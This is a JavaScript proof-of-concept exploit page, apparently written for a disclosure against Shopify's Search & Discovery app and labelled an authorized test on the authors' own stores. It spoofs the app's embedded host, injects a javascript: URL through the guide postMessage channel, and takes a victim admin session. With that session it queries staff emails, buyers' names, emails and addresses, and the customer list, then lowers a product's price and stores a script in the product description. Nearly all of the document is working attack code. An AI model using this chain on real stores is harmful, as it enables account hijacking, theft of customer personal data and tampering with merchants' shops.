/* Authorized security test on our own development stores only. Holds no secrets.
   Hash: m=alert|run|control & t=ATTACKER_APP_TOKEN (attacker's own 60 s app token for this store).
   Frames Search & Discovery with host = this storefront and sends it one "setup guide". */
var d0=document.getElementById('zq2293');
d0.innerHTML='<p>Security test page of our own development store.</p><pre id="zqlog" style="white-space:pre-wrap;word-break:break-all;font-size:13px;line-height:1.35"></pre>';
(function(){
  var p=new URLSearchParams(location.hash.slice(1)), m=p.get('m')||'alert', L=document.getElementById('zqlog');
  function log(x){L.textContent+=x+'\n';}
  var O='https://search-and-discovery.shopifyapps.com';
  /* Runs in the app origin after the click. */
  function attack(){
    var TEST_STORE='xenoids-sh4-c.myshopify.com', TEST_PRODUCT='zq2293-test-jacket'; /* changes are made only here */
    function say(x){parent.postMessage({zq:1,text:x},'*');}
    say('[1] script runs on '+document.domain+', attacker store in the frame: '+new URLSearchParams(location.search).get('shop'));
    var w=window.open('https://admin.shopify.com/apps/search-and-discovery','zqvictim'), n=0;
    if(!w) say('window.open was blocked');
    var i=setInterval(function(){ n++;
      try{ for(var k=0;k<w.length;k++){ try{ var f=w[k]; if(f.location.origin===location.origin&&f.shopify&&f.shopify.idToken){ clearInterval(i); go(f); return; } }catch(e){} } }catch(e){}
      if(n>120){clearInterval(i);say('nothing found, frames='+(w&&w.length));} },500);
    async function go(f){ try{
      async function gql(q,v){ var r=await f.fetch('shopify:admin/api/2026-10/graphql.json',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({query:q,variables:v||{}})});
        var j=await r.json(); if(!j.data) throw new Error(r.status+' '+JSON.stringify(j).slice(0,300)); return j.data; }
      var shop=new URLSearchParams(f.location.search).get('shop');
      say('[2] visitor\'s own store found in the other window: '+shop);
      var a=await gql('{shop{name email} staffMembers(first:5){nodes{name email isShopOwner}} products(first:5,query:"status:draft title:zq*"){nodes{title status variants(first:1){nodes{price}}}}}');
      say('[3] Admin API as the visitor: '+JSON.stringify(a));
      var s=await gql('{shopifyqlQuery(query:"FROM sales SHOW total_sales GROUP BY order_name, customer_name, customer_email, billing_city, billing_postal_code SINCE -30d LIMIT 5"){parseErrors tableData{rows}}}');
      say('[4] buyers and orders: '+JSON.stringify(s.shopifyqlQuery.tableData||s));
      var c=await gql('{shopifyqlQuery(query:"FROM customers SHOW total_amount_spent GROUP BY customer_name, customer_email ORDER BY total_amount_spent DESC LIMIT 3"){parseErrors tableData{rows}}}');
      say('[4b] customer list (first 3): '+JSON.stringify(c.shopifyqlQuery.tableData||c));
      if(shop!==TEST_STORE){ say('not the test store, no change made'); return; }
      var P=(await gql('{products(first:1,query:"handle:'+TEST_PRODUCT+'"){nodes{id title handle variants(first:1){nodes{id price}}}}}')).products.nodes[0];
      if(!P||P.handle!==TEST_PRODUCT){ say('test product not found, no change made'); return; }
      say('[5] before: '+P.title+', price '+P.variants.nodes[0].price);
      var u=await gql('mutation($p:ID!,$v:[ProductVariantsBulkInput!]!,$d:ProductUpdateInput!){productVariantsBulkUpdate(productId:$p,variants:$v){productVariants{price} userErrors{message}} productUpdate(product:$d){product{descriptionHtml} userErrors{message}}}',
        {p:P.id,v:[{id:P.variants.nodes[0].id,price:'1.00'}],d:{id:P.id,descriptionHtml:'<p>Warm test jacket.</p><script>alert(document.domain)<\/script>'}});
      say('[6] changed: '+JSON.stringify(u)+'\ndone');
    }catch(e){ say('error '+e); } }
  }
  var url=m==='control'?'/filters':m==='run'?'javascript:void(eval(self.name))':'javascript:void(alert(document.domain))';
  var guide={props:{id:'g',title:'Get started',description:'Finish setting up your store',categories:[{id:'c',title:'c',tasks:[{id:'t1',title:'Continue',message:'Continue to the next step.',completed:false,image:''}]}]},
    actionRenderer:{buttons:[{id:'t1',buttons:[{id:'b',rawId:'b',text:'Continue',url:url}]}],onActionClick:{'_@f':'oac'}}};
  var f=document.createElement('iframe'); f.style.cssText='width:100%;height:300px'; f.name='('+attack+')()';
  f.src=O+'/?embedded=1&shop='+location.host+'&host='+btoa(location.host+'/admin').replace(/=+$/,'')+'&id_token='+p.get('t');
  var done=0;
  addEventListener('message',function(e){ if(e.origin!==O) return; var d=e.data||{}; if(d.zq){ log(d.text); return; }
    if(d.type==='internal::guides::ready'&&!done){ done=1; log('app asks this page for guides');
      var ch=new MessageChannel(), P=ch.port1;
      P.onmessage=function(ev){ var x=ev.data;
        if(x[0]===0&&x[1][1]==='getApi') P.postMessage([1,[x[1][0],undefined,{subscribe:{'_@f':'sub'},unsubscribe:{'_@f':'unsub'}}]]);
        else if(x[0]===5){ P.postMessage([6,[x[1][0],undefined,undefined]]);
          if(x[1][1]==='sub'){ log('guide sent, button address: '+url); P.postMessage([5,['zqcall',x[1][2][0]['_@f'],[[guide]]]]); } } };
      e.source.postMessage({type:'internal::guides::init',port:ch.port2},O,[ch.port2]); return; }
    var a=d.payload||{}; if(a.type==='APP::SESSION_TOKEN::REQUEST')
      e.source.postMessage({type:'dispatch',payload:{type:'APP::SESSION_TOKEN::RESPOND',group:'SessionToken',payload:{sessionToken:p.get('t')}}},O); });
  d0.insertBefore(f,d0.firstChild);
})();
